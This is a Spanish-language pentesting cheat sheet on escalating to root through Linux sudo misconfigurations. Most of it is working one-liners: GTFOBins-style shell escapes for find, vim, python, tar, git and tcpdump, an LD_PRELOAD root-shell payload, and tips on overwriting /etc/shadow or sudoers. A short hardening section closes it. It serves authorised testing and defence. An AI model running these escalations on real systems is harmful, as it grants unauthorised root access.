---
tags: [pentest, privesc, linux, sudo, suoders]
---

# Sudo Misconfigurations

Primera comprobación en cualquier escalada local: `sudo -l`. Solo en **labs y scope autorizado**. Referencia: [GTFOBins sudo](https://gtfobins.github.io/#sudo).

## Enumeración

```sh
sudo -l                              # pide contraseña del usuario actual
sudo -l -U USER                      # si ya eres root, ver reglas de otro
grep -vE '^#|^$' /etc/sudoers /etc/sudoers.d/*
sudo -V | grep -iE 'secure-path|env_reset|authenticate|timestamp'
```

Salida típica explotable:

```text
User USER may run the following commands on HOST:
    (ALL) NOPASSWD: /usr/bin/find
    (root) NOPASSWD: /usr/bin/vim, /usr/bin/less
    (ALL : ALL) ALL
```

Si pide contraseña: `strings /usr/bin/sudo`? No — primero busca la clave en `~/.bash_history`, `.env`, configs, `unshadow` + John/Hashcat ([[08 - Contrasenas Hashes y Cracking]]).

## Binarios con `NOPASSWD` explotables (GTFOBins)

| Comando permitido | Escalada |
|---|---|
| `bash`, `sh`, `zsh`, `dash` | `sudo bash` / `sudo sh` |
| `find` | `sudo find . -exec /bin/sh \; -quit` |
| `vim`, `vi`, `nvim` | `sudo vim -c '!sh'` |
| `less`, `more`, `man` | `sudo less /etc/hosts` → `!/bin/sh` |
| `python3`, `python` | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
| `perl`, `ruby`, `php`, `lua` | `sudo perl -e 'exec "/bin/sh";'` |
| `awk`, `sed`, `nano`, `ed` | `sudo awk 'BEGIN{system("/bin/sh")}'` |
| `tar`, `zip`, `7z` | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
| `git` | `sudo git -c core.pager='sh -c "exec sh 0<&1"' log` o `sudo git help config` → `!sh` |
| `ftp`, `curl`, `wget`, `ssh` | `sudo ftp` → `!/bin/sh`; `sudo ssh -o ProxyCommand=';sh 0<&2 1>&2' x` |
| `env` | `sudo env /bin/sh` |
| `nmap` (antiguo) | `sudo nmap --interactive` → `!sh` |
| `mount`, `cp`, `mv`, `chmod` | Sobrescribir `/etc/sudoers` o `/etc/shadow` |
| `systemctl`, `service`, `journalctl` | `sudo journalctl` → `!sh`; o modificar un service unit |
| `su` | `sudo su` |
| `pkexec`, `gdb`, `strace`, `tcpdump` | `sudo tcpdump -n -i any -w /dev/null -z /bin/sh -Z ...` / `sudo strace -o /dev/null /bin/sh` |

## Truco de `sudoedit` / wildcard en sudoers

```text
USER ALL=(root) NOPASSWD: /usr/bin/vim /etc/http.conf
```
- `sudoedit` o `vim /etc/http.conf /etc/sudoers` si no hay `NOEXEC` ni ruta absoluta estricta.
- Reglas con `*` al final (`/usr/bin/*`) permiten cualquier binario de ese directorio.
- `(ALL)` sin `NOPASSWD` pero con `!authenticate` en Defaults → tampoco pide clave.

## Variables de entorno y `env_reset`

```sh
# Si sudoers tiene !env_reset o env_keep += LD_PRELOAD:
echo 'int __attribute__((constructor)) init(){setuid(0);setgid(0);execl("/bin/sh","sh",0);}' > /tmp/x.c
gcc -shared -fPIC -o /tmp/x.so /tmp/x.c
sudo LD_PRELOAD=/tmp/x.so /usr/bin/id

# Con env_keep += PYTHONPATH / PERL5LIB / LD_LIBRARY_PATH → inyección de librería
# Si NOEXEC está activo, los shells desde less/vim fallan; buscar otra vía
```

## Defensa (Blue Team)

```bash
# Regla estricta: ruta absoluta, sin wildcards, sin binarios intérpretes
user ALL=(root) /usr/bin/systemctl restartnginx
# Opciones recomendadas en /etc/sudoers:
Defaults env_reset, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
Defaults noexec, use_pty, logfile=/var/log/sudo.log, timestamp_timeout=0
```

Ver [[07-PRIVESC-LINUX/SUID SGID Capabilities|SUID / Capabilities]] y [[07-PRIVESC-LINUX/Linux Privilege Escalation Checklist|Checklist]].
